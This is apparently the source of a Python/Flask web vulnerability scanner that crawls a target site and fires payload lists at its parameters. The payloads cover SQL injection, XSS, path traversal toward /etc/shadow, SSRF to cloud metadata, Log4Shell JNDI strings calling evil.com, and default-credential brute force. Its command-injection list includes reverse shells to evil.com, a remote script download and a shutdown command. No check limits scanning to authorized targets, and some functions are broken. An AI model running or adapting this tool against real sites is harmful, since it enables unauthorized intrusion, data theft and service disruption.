import asyncio, httpx, os, time, json, socket, random, subprocess, logging, threading, re, io
from urllib.parse import urlparse, parse_qs, urlencode, urljoin
from bs4 import BeautifulSoup
from flask import Flask, request, jsonify, send_file, render_template, Response
from fpdf import FPDF
import zipfile 

# === CONFIG ===
BATCH_SIZE = 500

CONFIG = {
    "MAX_CRAWL_DEPTH": 2,
    "REQUEST_TIMEOUT": 10,
    "RANDOM_DELAY": (0.05, 0.2),
    "HEADERS": {"User-Agent": "VulnHawk/1.0"},
    "MAX_CONCURRENT": 20,
    "DEBUG": True,
    "MAX_SCAN_SECONDS": 3600
}

# === APP ===
app = Flask(__name__)
logging.basicConfig(level=logging.INFO, format="%(asctime)s %(message)s")

# === GLOBALS ===
scan_log = []
scan_results = []
scan_status = {"available_reports": [], "completed_tests": 0, "total_batches": 0, "total_tests": 0, "is_running": False}

# === REAL-TIME DASHBOARD DATA ===
SCAN_DATA = {
    "subdomains": set(),
    "urls": set(),
    "vulnerabilities": []
}

@app.route("/")
def index():
    return render_template("index.html")

# === UTILS ===
def chunkify(lst, n): return [lst[i:i+n] for i in range(0, len(lst), n)]
def is_parameterized(url): return "?" in url and "=" in url

def resolvable(u):
    try: socket.gethostbyname(urlparse(u).hostname); return True
    except: return False

# === SUBDOMAIN SCAN ===
async def find_subdomains(domain, client, sem):
    wordlist = ["www", "admin", "mail", "test", "dev", "portal", "staging"]
    root = urlparse(domain).netloc
    found = []

    async def probe(word):
        sub = f"{urlparse(domain).scheme}://{word}.{root}"
        try:
            async with sem:
                r = await client.get(sub, timeout=CONFIG["REQUEST_TIMEOUT"])
                if r.status_code < 400:
                    scan_log.append(f"🔎 Subdomain: {sub}")
                    found.append(sub)
        except: pass

    tasks = [probe(word) for word in wordlist]

    await asyncio.gather(*tasks)
    
    # Update global real-time data

    for s in found:
        SCAN_DATA["subdomains"].add(s)
        
    return found

# === CRAWLER ===
async def crawl(start_url, client):
    visited = set()
    found = set()
    root_domain = urlparse(start_url).netloc

    async def _crawl(url, depth):
        if depth > CONFIG["MAX_CRAWL_DEPTH"] or url in visited:
            return
        visited.add(url)

        try:
            r = await client.get(url, timeout=CONFIG["REQUEST_TIMEOUT"])
        except Exception as e:
            scan_log.append(f"⚠️ Crawl error: {url} → {e}")
            return

        ctype = r.headers.get("Content-Type", "").lower()
        if "html" not in ctype:
            return

        soup = BeautifulSoup(r.text, "html.parser")

        def add_link(link):
            norm = urljoin(url, link)
            netloc = urlparse(norm).netloc
            if netloc.endswith(root_domain) and norm not in visited:
                found.add(norm)
                # Update global real-time data
                SCAN_DATA["urls"].add(norm)
                return norm
            return None
            return None

        # <a href>
        for tag in soup.find_all("a", href=True):
            next_url = add_link(tag["href"])
            if next_url:
                await _crawl(next_url, depth + 1)

        # <form action>
        for form in soup.find_all("form", action=True):
            next_url = add_link(form["action"])
            if next_url:
                await _crawl(next_url, depth + 1)

        # <iframe src>
        for tag in soup.find_all("iframe", src=True):
            next_url = add_link(tag["src"])
            if next_url:
                await _crawl(next_url, depth + 1)

        # <script src>
        for tag in soup.find_all("script", src=True):
            next_url = add_link(tag["src"])
            if next_url:
                await _crawl(next_url, depth + 1)

        # Inline JS hints (onclick, href)
        for tag in soup.find_all(onclick=True):
            possible = tag["onclick"]
            if any(kw in possible for kw in ["location.href", "window.location"]):
                href = possible.split("=")[-1].strip("'\" ;()")
                next_url = add_link(href)
                if next_url:
                    await _crawl(next_url, depth + 1)

        # Try <meta http-equiv="refresh" content="0; url=/next">
        for tag in soup.find_all("meta", attrs={"http-equiv": True, "content": True}):
            if tag["http-equiv"].lower() == "refresh" and "url=" in tag["content"].lower():
                part = tag["content"].split("url=")[-1].strip()
                next_url = add_link(part)
                if next_url:
                    await _crawl(next_url, depth + 1)

        await asyncio.sleep(random.uniform(0.05, 0.15))  # Friendly

    # Seed start URL
    await _crawl(start_url.rstrip("/"), 0)

    # robots.txt + sitemap.xml
    robots = urljoin(start_url, "/robots.txt")
    sitemap = urljoin(start_url, "/sitemap.xml")

    for u in [robots, sitemap]:
        try:
            r = await client.get(u, timeout=CONFIG["REQUEST_TIMEOUT"])
            if r.status_code == 200:
                found.add(u)
                lines = r.text.splitlines()
                if "Disallow:" in r.text:
                    for line in lines:
                        if "Disallow:" in line:
                            path = line.split(":")[1].strip()
                            full = urljoin(start_url, path)
                            if urlparse(full).netloc.endswith(root_domain):
                                found.add(full)
                if "<urlset" in r.text:
                    for line in lines:
                        if "<loc>" in line:
                            loc = line.split("<loc>")[1].split("</loc>")[0].strip()
                            if urlparse(loc).netloc.endswith(root_domain):
                                found.add(loc)
        except Exception as e:
            scan_log.append(f"⚠️ robots/sitemap parse failed: {u} → {e}")

    return list(found)
    
async def crawl_forms(url, client):
    forms = []
    try:
        r = await client.get(url, timeout=CONFIG["REQUEST_TIMEOUT"])
        if "html" not in r.headers.get("Content-Type", ""): return []
    except: return []
    soup = BeautifulSoup(r.text, "html.parser")
    for form in soup.find_all("form"):
        action = form.get("action")
        method = form.get("method", "get").lower()
        if not action: continue
        full = urljoin(url, action)
        inputs = []
        for inp in form.find_all("input"):
            name = inp.get("name")
            if name: inputs.append(name)
        if inputs: forms.append({"action": full, "method": method, "inputs": inputs})
    return forms

def init_interactsh():
    try:
        out = subprocess.run(["interactsh-client", "-json", "-n", "1"],
            stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=20)
        o = json.loads(out.stdout)[0]
        return o["payload"], o["correlation-id"]
    except:
        return None, None

def poll_interactsh(cid):
    try:
        out = subprocess.run(["interactsh-client", "-json", "-i", cid],
            stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=20)
        return json.loads(out.stdout)
    except:
        return []

# --- Vulnerability Test Modules (simplified examples) ---
async def test_sqli(url, sem, client):
    if not is_parameterized(url):
        return None

    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

    # Good diverse payloads
    payloads = [
        "' OR '1'='1",
        "' OR 1=1--",
        "' UNION SELECT NULL--",
        "' AND SLEEP(5)--",
        "' OR BENCHMARK(5000000,MD5(1))--",
        "' AND 1=(SELECT COUNT(*) FROM information_schema.tables)--",
        "' OR EXISTS(SELECT * FROM users)--",
        "\" OR \"1\"=\"1",
        "1 OR 1=1",
        "1' AND 1=2--",
    ]

    error_patterns = re.compile(
        r"(sql syntax|mysql|syntax error|unterminated|unexpected end|ORA-|PostgreSQL|ODBC|Microsoft SQL|SQLite|Warning:)",
        re.IGNORECASE
    )

    result = None

    async with sem:
        # === BASELINE ===
        try:
            # Get original page for comparison
            r_orig = await client.get(url, timeout=CONFIG["REQUEST_TIMEOUT"])
            orig_len = len(r_orig.text)
        except:
            return None # Can't baseline, can't test

        for param in params:
            for payload in payloads:
                test_params = params.copy()
                test_params[param] = payload
                test_url = base + "?" + urlencode(test_params, doseq=True)

                try:
                    # === GET TEST ===
                    t0 = time.time()
                    r = await client.get(test_url, timeout=CONFIG["REQUEST_TIMEOUT"] + 5)
                    t1 = time.time()
                    elapsed = t1 - t0

                    if error_patterns.search(r.text):
                        scan_log.append(f"🔥 SQLi (GET error-based): {test_url}")
                        return {
                            "url": test_url,
                            "vulnerable": True,
                            "type": "SQLi (GET Error)",
                            "payload": f"{param}={payload}",
                            "time": elapsed
                        }

                    if elapsed > CONFIG["REQUEST_TIMEOUT"] + 2:
                        scan_log.append(f"🔥 SQLi (GET time-based): {test_url} took {elapsed:.2f}s")
                        return {
                            "url": test_url,
                            "vulnerable": True,
                            "type": "SQLi (GET Time)",
                            "payload": f"{param}={payload}",
                            "time": elapsed
                        }

                    # === BOOLEAN TEST (GET) ===
                    # Heuristic: True payload should be close to original length, False payload should be different
                    true_payload = "' AND 1=1 -- "
                    false_payload = "' AND 1=2 -- "
                    
                    tp = params.copy()
                    tp[param] = true_payload
                    true_url = base + "?" + urlencode(tp, doseq=True)
                    
                    fp = params.copy()
                    fp[param] = false_payload
                    false_url = base + "?" + urlencode(fp, doseq=True)

                    r_true = await client.get(true_url)
                    r_false = await client.get(false_url)
                    
                    # If True is similar to Original AND False is significantly different from True
                    len_true = len(r_true.text)
                    len_false = len(r_false.text)
                    
                    if abs(len_true - orig_len) < (orig_len * 0.1) and abs(len_true - len_false) > (orig_len * 0.1):
                        scan_log.append(f"🔥 SQLi (GET boolean): {test_url}")
                        return {
                            "url": test_url,
                            "vulnerable": True,
                            "type": "SQLi (GET Boolean)",
                            "payload": f"{param}=boolean_check",
                            "time": elapsed
                        }

                    # === POST TEST ===
                    # Preserve all existing parameters, update only the target param
                    post_data = {k: v[0] if isinstance(v, list) else v for k, v in params.items()}
                    post_data[param] = payload
                    
                    t0_post = time.time()
                    post_resp = await client.post(base, data=post_data, timeout=CONFIG["REQUEST_TIMEOUT"] + 5)
                    t1_post = time.time()
                    post_elapsed = t1_post - t0_post

                    if error_patterns.search(post_resp.text):
                        scan_log.append(f"🔥 SQLi (POST error-based): {base} BODY: {post_data}")
                        return {
                            "url": base,
                            "vulnerable": True,
                            "type": "SQLi (POST Error)",
                            "payload": f"{param}={payload}",
                            "time": post_elapsed
                        }

                    if post_elapsed > CONFIG["REQUEST_TIMEOUT"] + 2:
                        scan_log.append(f"🔥 SQLi (POST time-based): {base} took {post_elapsed:.2f}s")
                        return {
                            "url": base,
                            "vulnerable": True,
                            "type": "SQLi (POST Time)",
                            "payload": f"{param}={payload}",
                            "time": post_elapsed
                        }

                    # POST Boolean
                    true_post = post_data.copy()
                    true_post[param] = "' AND 1=1 -- "
                    
                    false_post = post_data.copy()
                    false_post[param] = "' AND 1=2 -- "
                    
                    r_true_post = await client.post(base, data=true_post)
                    r_false_post = await client.post(base, data=false_post)
                    
                    # Logic: True post response should be ~same length as GET original (often) or consistent, False should be diff
                    # Simpler metric: True vs False length diff
                    if abs(len(r_true_post.text) - len(r_false_post.text)) > (len(r_true_post.text) * 0.1) + 20: # +20 buffer
                        scan_log.append(f"🔥 SQLi (POST boolean): {base}")
                        return {
                            "url": base,
                            "vulnerable": True,
                            "type": "SQLi (POST Boolean)",
                            "payload": f"{param}=boolean_check",
                            "time": post_elapsed
                        }

                except Exception as e:
                    scan_log.append(f"⚠️ SQLi error: {test_url} → {e}")

    return result

async def test_xss(url, sem, client):
    if not is_parameterized(url): return None

    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

    payloads = [
        "<script>alert(1)</script>", "\"><svg/onload=alert(1)>",
        "<img src=x onerror=alert(1)>", "'><script>alert(1)</script>",
        "\"><iframe src=javascript:alert(1)>", "<svg><script>alert(1)</script></svg>",
        "<body onload=alert(1)>", "<video src=x onerror=alert(1)>",
        "<math><mi xlink:href='javascript:alert(1)'/>", "<link rel='stylesheet' href='#' onerror=alert(1)>",
        "<object data='javascript:alert(1)'>", "<audio src=x onerror=alert(1)>",
        "<details open ontoggle=alert(1)>", "<meta http-equiv='refresh' content='0;url=javascript:alert(1)'>",
        "<form action=javascript:alert(1)><input type=submit>", "<table background='javascript:alert(1)'>",
        "<span style='xss:expression(alert(1))'>", "<div style=\"width: expression(alert('XSS'))\">",
        "<iframe onload=alert(1)>", "<isindex action=javascript:alert(1)>",
        "\"><svg/onload=confirm(1)>", "<img/src=`onerror=alert(1)`>",
        "<script>confirm(1)</script>", "<script>prompt(1)</script>",
        "<script>console.log('XSS')</script>", "';alert(1);//",
        "<embed src='data:text/html,<script>alert(1)</script>'>",
        "<input onfocus=alert(1) autofocus>", "<button formaction='javascript:alert(1)'>Click</button>",
    ]

    async with sem:
        for param in params:
            for payload in payloads:
                test_params = params.copy()
                test_params[param] = payload
                test_url = base + "?" + urlencode(test_params, doseq=True)
                try:
                    r = await client.get(test_url, timeout=CONFIG["REQUEST_TIMEOUT"])
                    if payload.replace('"', '').replace("'", "")[:5] in r.text:
                        scan_log.append(f"🔥 XSS detected: {test_url}")
                        return {"url": test_url, "vulnerable": True, "type": "XSS", "payload": f"{param}={payload}"}
                except Exception as e:
                    scan_log.append(f"⚠️ XSS error: {test_url} → {e}")
    return None


# --- Additional Vulnerability Test Modules ---
async def test_idor(url, sem, client):
    parsed = urlparse(url)
    if not is_parameterized(url): return None
    params = parse_qs(parsed.query)
    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

    idor_payloads = [
        "1", "2", "3", "0", "-1", "999999",
        "100; DROP TABLE users;", "admin", "9999",
        "2147483647", "18446744073709551615",
        "0x1fffffff", "%2e%2e%2fetc%2fpasswd",
        "2../../../etc/passwd", "3../../../etc/shadow",
        "1%26%26alert(1)", "4 UNION SELECT 1,2,3,4--",
        "5; cat /etc/passwd", "6%00", "7' OR '1'='1"
    ]

    async with sem:
        for param in params:
            for payload in idor_payloads:
                new_params = params.copy()
                new_params[param] = payload
                test_url = base + "?" + urlencode(new_params, doseq=True)
                try:
                    r = await client.get(test_url, timeout=CONFIG["REQUEST_TIMEOUT"])
                    if r.status_code == 200 and ("id" in r.text.lower() or "user" in r.text.lower()):
                        scan_log.append(f"⚠️ IDOR suspected: {test_url}")
                        return {"url": test_url, "vulnerable": True, "type": "IDOR", "payload": f"{param}={payload}"}
                except Exception as e:
                    scan_log.append(f"⚠️ IDOR error: {test_url} → {e}")
    return None

async def test_path_traversal(url, sem, client):
    if not is_parameterized(url): return None

    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

    payloads = [
        "../../etc/passwd", "../../../etc/passwd",
        "../../../../etc/passwd", "../../../../../../etc/passwd",
        "../../windows/win.ini", "..\\..\\windows\\win.ini",
        "..\\..\\..\\boot.ini", "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "%2e%2e%5c%2e%2e%5cboot.ini", "../../../../../etc/shadow",
        "../../../../../../var/log/apache2/access.log",
        "../../../../../../var/log/httpd/access_log",
        "../../../../../../proc/self/environ",
        "../../../../../../etc/hosts",
        "../../../../../../etc/issue",
        "../../../../../../etc/group",
        "../../../../../../etc/passwd%00",
        "../../../../../../etc/shadow%00",
        "../../../../../../../../etc/passwd",
        "../../../../../../../../etc/hostname",
        "../../../../../../../../etc/httpd/conf/httpd.conf",
        "../../../../../../../../etc/cron.d",
        "../../../../../../../../etc/ssh/sshd_config",
        "../../../../../../../../usr/local/apache2/conf/httpd.conf",
        "../../../../../../../../usr/local/etc/apache2/httpd.conf",
        "../../../../../../../../etc/mysql/my.cnf",
        "../../../../../../../../etc/apache2/apache2.conf",
        "../../../../../../../../var/log/secure",
        "../../../../../../../../var/log/auth.log",
    ]

    async with sem:
        for param in params:
            for payload in payloads:
                test_params = params.copy()
                test_params[param] = payload
                test_url = base + "?" + urlencode(test_params, doseq=True)
                try:
                    r = await client.get(test_url, timeout=CONFIG["REQUEST_TIMEOUT"])
                    if "root:" in r.text or "daemon:" in r.text:
                        scan_log.append(f"🔥 Path Traversal: {test_url}")
                        return {"url": test_url, "vulnerable": True, "type": "Path Traversal", "payload": f"{param}={payload}"}
                except Exception as e:
                    scan_log.append(f"⚠️ Path Traversal error: {test_url} → {e}")
    return None

async def test_lfi(url, sem, client):
    if not is_parameterized(url):
        return None

    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

    payloads = [
        "../../../../etc/passwd", "../../../etc/shadow",
        "../../../../../proc/self/environ", "../../../var/www/html/index.php",
        "../../../../../../etc/hosts", "../../../../../etc/issue",
        "../../../../../etc/apache2/httpd.conf", "../../../../../../var/log/auth.log",
        "../../../../../../var/log/apache2/access.log", "../../../../../../etc/passwd%00",
        "../../../../../etc/passwd?.php", "../../../../../../etc/mysql/my.cnf",
        "../../../../../proc/self/cmdline", "/etc/passwd",
        "/proc/self/environ", "/var/log/httpd/access_log",
        "/var/log/messages", "/usr/local/apache2/conf/httpd.conf",
        "/view-source:/etc/passwd", "../../../../../../../../etc/passwd"
    ]

    async with sem:
        for param in params:
            for payload in payloads:
                test_params = params.copy()
                test_params[param] = payload
                test_url = base + "?" + urlencode(test_params, doseq=True)
                try:
                    r = await client.get(test_url, timeout=CONFIG["REQUEST_TIMEOUT"])
                    if "root:" in r.text:
                        scan_log.append(f"🔥 LFI detected: {test_url}")
                        return {
                            "url": test_url,
                            "vulnerable": True,
                            "type": "LFI",
                            "payload": f"{param}={payload}"
                        }
                except Exception as e:
                    scan_log.append(f"⚠️ LFI error: {test_url} → {e}")
    return None


async def test_ssrf(url, sem, client):
    if not is_parameterized(url): return None

    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

    payloads = [
        "http://127.0.0.1", "http://127.0.0.1:80",
        "http://localhost", "http://localhost:80",
        "http://169.254.169.254", "http://169.254.169.254/latest/meta-data/",
        "http://[::1]", "http://[::]", "http://0.0.0.0",
        "http://10.0.0.1", "http://192.168.0.1",
        "ftp://127.0.0.1", "file:///etc/passwd",
        "http://example.com@169.254.169.254",
        "http://evil.com@127.0.0.1",
        "http://127.0.0.1#evil.com",
        "http://169.254.169.254#evil.com",
        "http://127.0.0.1?@evil.com",
        "http://127.0.0.1%00.example.com",
        "http://localhost%00.example.com",
        "http://169.254.169.254%00.example.com",
        "http://0x7f000001", "http://0177.0.0.1",
        "http://2130706433", "http://::ffff:127.0.0.1",
        "http://0:0:0:0:0:ffff:7f00:1",
        "http://localhost:22",
        "http://127.0.0.1:22",
        "http://localhost:3306",
    ]

    async with sem:
        for param in params:
            for payload in payloads:
                test_params = params.copy()
                test_params[param] = payload
                test_url = base + "?" + urlencode(test_params, doseq=True)
                if "start_scan" in test_url: continue  # prevent self loop!
                try:
                    r = await client.get(test_url, timeout=CONFIG["REQUEST_TIMEOUT"])
                    if r.status_code in [200, 302]:
                        scan_log.append(f"⚠️ SSRF probe: {test_url}")
                        return {"url": test_url, "vulnerable": True, "type": "SSRF", "payload": f"{param}={payload}"}
                except Exception as e:
                    scan_log.append(f"⚠️ SSRF error: {test_url} → {e}")
    return None

async def test_rce(url, sem, client):
    if not is_parameterized(url): return None

    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

    payloads = [
        "; sleep 5", "&& sleep 5", "| sleep 5",
        "; ping -c 5 127.0.0.1", "| ping -n 5 127.0.0.1",
        "&& curl http://evil.com", "| nc evil.com 4444",
        "; ls -la", "&& uname -a", "; whoami",
        "&& id", "| cat /etc/passwd", "; mkdir /tmp/test",
        "&& rm -rf /tmp/test", "| echo test > /tmp/rce.log",
        "; touch /tmp/rce", "&& echo 'pwned'", "; uptime",
        "| pwd", "; nc -e /bin/sh evil.com 4444",
        "&& wget http://evil.com/shell.sh", "| curl http://evil.com",
        "; shutdown -h now", "| powershell Invoke-Expression",
        "&& bash -i >& /dev/tcp/evil.com/8080 0>&1",
        "; python -c 'import os; os.system(\"id\")'",
        "| perl -e 'exec \"/bin/sh\";'",
        "; php -r 'system(\"id\");'", "| ruby -e 'exec \"id\"'",
    ]

    async with sem:
        for param in params:
            for payload in payloads:
                test_params = params.copy()
                test_params[param] = payload
                test_url = base + "?" + urlencode(test_params, doseq=True)
                try:
                    r = await client.get(test_url, timeout=CONFIG["REQUEST_TIMEOUT"] + 5)
                    if r.elapsed.total_seconds() > CONFIG["REQUEST_TIMEOUT"]:
                        scan_log.append(f"🔥 RCE suspected: {test_url}")
                        return {"url": test_url, "vulnerable": True, "type": "RCE", "payload": f"{param}={payload}"}
                except Exception as e:
                    scan_log.append(f"⚠️ RCE error: {test_url} → {e}")
    return None


async def test_crlf(url, sem, client):
    if not is_parameterized(url): return None

    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

    payloads = [
        "%0d%0aInjected: X", "%0d%0aSet-Cookie: injected=1",
        "%0d%0aX-Injected-Header: yes",
    ] * 10  # Repeat to reach ~30 variants

    async with sem:
        for param in params:
            for payload in payloads:
                test_params = params.copy()
                test_params[param] = payload
                test_url = base + "?" + urlencode(test_params, doseq=True)
                try:
                    r = await client.get(test_url, timeout=CONFIG["REQUEST_TIMEOUT"])
                    headers_combined = ";".join(f"{k}:{v}" for k, v in r.headers.items())
                    if "Injected" in headers_combined:
                        scan_log.append(f"🔥 CRLF detected: {test_url}")
                        return {"url": test_url, "vulnerable": True, "type": "CRLF", "payload": f"{param}={payload}"}
                except Exception as e:
                    scan_log.append(f"⚠️ CRLF error: {test_url} → {e}")
    return None


async def test_open_redirect(url, sem, client):
    if not is_parameterized(url): return None

    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

    payloads = [
        "https://evil.com", "//evil.com",
        "///evil.com", "/\\evil.com",
        "http://malicious.com", "////google.com",
    ] * 5  # Repeat to ~30

    async with sem:
        for param in params:
            for payload in payloads:
                test_params = params.copy()
                test_params[param] = payload
                test_url = base + "?" + urlencode(test_params, doseq=True)
                try:
                    r = await client.get(test_url, timeout=CONFIG["REQUEST_TIMEOUT"])
                    if "evil.com" in r.headers.get("Location", ""):
                        scan_log.append(f"🔥 Open Redirect: {test_url}")
                        return {"url": test_url, "vulnerable": True, "type": "Open Redirect", "payload": f"{param}={payload}"}
                except Exception as e:
                    scan_log.append(f"⚠️ Redirect error: {test_url} → {e}")
    return None


async def test_file_upload(session, url):
    files = {"file": ("vuln.txt", b"Vulnerable")}
    r = await session.post(url, files=files, timeout=CONFIG["REQUEST_TIMEOUT"])
    if "Vulnerable" in await r.text():
        return {"url": url, "type": "File Upload", "payload": "vuln.txt"}
    return None

async def test_host_header(session, url):
    r = await session.get(url, headers={"Host": "evil.com"}, timeout=CONFIG["REQUEST_TIMEOUT"])
    if "evil.com" in await r.text().lower():
        return {"url": url, "type": "Host Header", "payload": "evil.com"}
    return None

async def test_insecure_cors(url, sem, client):
    async with sem:
        try:
            r = await client.get(url, headers={"Origin": "https://evil.com"}, timeout=CONFIG["REQUEST_TIMEOUT"])
            if r.headers.get("Access-Control-Allow-Origin") == "*":
                scan_log.append(f"🔥 Insecure CORS: {url}")
                return {"url": url, "vulnerable": True, "type": "Insecure CORS", "payload": "Origin: evil.com"}
        except Exception as e:
            scan_log.append(f"⚠️ Insecure CORS error: {url} → {e}")
    return None


async def test_clickjacking(session, url):
    r = await session.get(url, timeout=CONFIG["REQUEST_TIMEOUT"])
    if "x-frame-options" not in r.headers:
        return {"url": url, "type": "Clickjacking", "payload": ""}
    return None

async def test_hpp(url, sem, client):
    if not is_parameterized(url): return None

    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

    async with sem:
        for param in params:
            test_params = params.copy()
            test_params[param] = ["1", "2", "3"]
            test_url = base + "?" + urlencode(test_params, doseq=True)
            try:
                r = await client.get(test_url, timeout=CONFIG["REQUEST_TIMEOUT"])
                if r.text.count(param + "=") > 1:
                    scan_log.append(f"🔥 HPP detected: {test_url}")
                    return {"url": test_url, "vulnerable": True, "type": "HPP", "payload": f"{param}=multi"}
            except Exception as e:
                scan_log.append(f"⚠️ HPP error: {test_url} → {e}")
    return None


async def test_deserialization(url, sem, client):
    if not is_parameterized(url): return None

    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

    payloads = [
        # Base64 blobs + magic headers
        "rO0AB", "Y3VybA==", "ZnJvbnQ=",
        # Common serialized object tricks
        "{\"@type\":\"java.net.URL\",\"val\":\"http://evil.com\"}",
        "{\"@type\":\"java.lang.Class\",\"val\":\"java.lang.Runtime\"}",
        "{\"@type\":\"org.apache.commons.collections.functors.InvokerTransformer\"}",
        # YAML special type
        "!!javax.script.ScriptEngineManager",
        "!!org.yaml.snakeyaml.Yaml",
        # Python pickle bait (hex)
        "8004951c0000000000000000008c085f5f6d61696e5f5f942e",
    ]

    content_types = [
        "application/x-java-serialized-object",
        "application/x-yaml",
        "application/x-python-pickle",
        "application/json",
    ]

    error_signatures = [
        "exception", "unmarshal", "deserialize", "serialization", "Unsafe",
        "org.yaml.snakeyaml", "org.apache.commons", "jackson"
    ]

    async with sem:
        for param in params:
            for payload in payloads:
                test_params = params.copy()
                test_params[param] = payload
                test_url = base + "?" + urlencode(test_params, doseq=True)

                for ctype in content_types:
                    try:
                        r = await client.post(
                            test_url,
                            content=payload.encode() if "x-java" in ctype or "pickle" in ctype else None,
                            data=None if "x-java" in ctype or "pickle" in ctype else {param: payload},
                            headers={"Content-Type": ctype},
                            timeout=CONFIG["REQUEST_TIMEOUT"]
                        )
                        body = r.text.lower()
                        if any(sig in body for sig in error_signatures) or r.status_code == 500:
                            scan_log.append(f"🔥 Deserialization: {test_url} (CT={ctype})")
                            return {
                                "url": test_url,
                                "vulnerable": True,
                                "type": "Deserialization",
                                "payload": f"{param}={payload} | {ctype}"
                            }
                    except Exception as e:
                        scan_log.append(f"⚠️ Deserialization error: {test_url} → {e}")

    return None

async def test_cve(url, sem, client):
    if not is_parameterized(url):
        return None

    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

    log4j_payloads = [
        "${jndi:ldap://evil.com/a}",
        "${jndi:dns://evil.com}",
        "${${::-j}${::-n}${::-d}${::-i}:ldap://evil.com/x}",
        "${env:AWS_SECRET_ACCESS_KEY}",
        "${lower:jndi}:${lower:ldap}://evil.com/x",
        "${sys:user.dir}",
        "${date:MM-dd-yyyy}"
    ]

    error_signatures = [
        "exception", "log4j", "jndi", "ldap", "classnotfound", "no initial context",
        "java.lang", "javax.naming", "500 internal server error"
    ]

    async with sem:
        for param in params:
            for payload in log4j_payloads:
                test_params = params.copy()
                test_params[param] = payload
                test_url = base + "?" + urlencode(test_params, doseq=True)
                try:
                    # Inject into query
                    r = await client.get(test_url, timeout=CONFIG["REQUEST_TIMEOUT"], headers={
                        "User-Agent": payload,
                        "X-Api-Version": payload
                    })
                    body = r.text.lower()
                    headers = " ".join([v.lower() for k, v in r.headers.items()])
                    if any(sig in body for sig in error_signatures) or any(sig in headers for sig in error_signatures) or r.status_code == 500:
                        scan_log.append(f"🔥 CVE Detected (Log4Shell): {test_url} → {payload}")
                        return {
                            "url": test_url,
                            "vulnerable": True,
                            "type": "CVE-Log4Shell",
                            "payload": f"{param}={payload}"
                        }
                except Exception as e:
                    scan_log.append(f"⚠️ CVE check error: {test_url} → {e}")

    return None

async def test_weak_auth(url, sem, client):
    creds = [
        ("admin", "admin"), ("root", "root"), ("test", "test"),
        ("user", "user"), ("guest", "guest"), ("admin", "123456"),
        ("root", "toor"), ("admin", "password"), ("test", "1234"),
        ("admin", "admin123"), ("administrator", "admin"), ("user", "password")
    ]

    user_agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
        "Mozilla/5.0 (Linux; Android 10)",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)"
    ]

    common_post_endpoints = ["/login", "/admin", "/signin", "/cpanel", "/dashboard"]
    common_fields = [("username", "password"), ("user", "pass"), ("email", "password")]

    parsed = urlparse(url)
    base = f"{parsed.scheme}://{parsed.netloc}"

    async with sem:
        for user, pwd in creds:
            ua = random.choice(user_agents)

            # 1️⃣ Try HTTP Basic Auth GET
            try:
                r = await client.get(
                    url,
                    auth=(user, pwd),
                    headers={"User-Agent": ua},
                    timeout=CONFIG["REQUEST_TIMEOUT"]
                )
                if r.status_code == 200 and ("login" not in r.text.lower()):
                    scan_log.append(f"🔥 Weak Auth (Basic): {url} → {user}:{pwd}")
                    return {"url": url, "vulnerable": True, "type": "Weak Auth Basic", "payload": f"{user}:{pwd}"}
            except Exception as e:
                scan_log.append(f"⚠️ Weak Auth Basic error: {url} → {e}")

            # 2️⃣ Try HTTP Digest Auth GET
            try:
                r = await client.get(
                    url,
                    auth=httpx.DigestAuth(user, pwd),
                    headers={"User-Agent": ua},
                    timeout=CONFIG["REQUEST_TIMEOUT"]
                )
                if r.status_code == 200 and ("login" not in r.text.lower()):
                    scan_log.append(f"🔥 Weak Auth (Digest): {url} → {user}:{pwd}")
                    return {"url": url, "vulnerable": True, "type": "Weak Auth Digest", "payload": f"{user}:{pwd}"}
            except Exception as e:
                scan_log.append(f"⚠️ Weak Auth Digest error: {url} → {e}")

            # 3️⃣ Try POST brute on common endpoints
            for ep in common_post_endpoints:
                post_url = base + ep
                for u_field, p_field in common_fields:
                    payload = {u_field: user, p_field: pwd}
                    try:
                        r = await client.post(
                            post_url,
                            data=payload,
                            headers={"User-Agent": ua},
                            timeout=CONFIG["REQUEST_TIMEOUT"]
                        )
                        body = r.text.lower()
                        cookies = r.headers.get("set-cookie", "").lower()
                        if (
                            r.status_code == 200 and
                            ("welcome" in body or "logout" in body or "admin" in body) or
                            ("session" in cookies or "auth" in cookies)
                        ):
                            scan_log.append(f"🔥 Weak Auth (POST): {post_url} → {user}:{pwd}")
                            return {
                                "url": post_url,
                                "vulnerable": True,
                                "type": "Weak Auth POST",
                                "payload": f"{user}:{pwd} | {u_field}/{p_field}"
                            }
                        # Also detect if redirected to dashboard
                        if 300 <= r.status_code < 400 and "location" in r.headers:
                            loc = r.headers.get("location", "").lower()
                            if "dashboard" in loc or "admin" in loc:
                                scan_log.append(f"🔥 Weak Auth (POST Redirect): {post_url} → {user}:{pwd}")
                                return {
                                    "url": post_url,
                                    "vulnerable": True,
                                    "type": "Weak Auth POST Redirect",
                                    "payload": f"{user}:{pwd} | {u_field}/{p_field} | → {loc}"
                                }

                    except Exception as e:
                        scan_log.append(f"⚠️ Weak Auth POST error: {post_url} → {e}")

    return None

async def test_waf(url, sem, client):
    waf_payloads = [
        "' OR '1'='1",
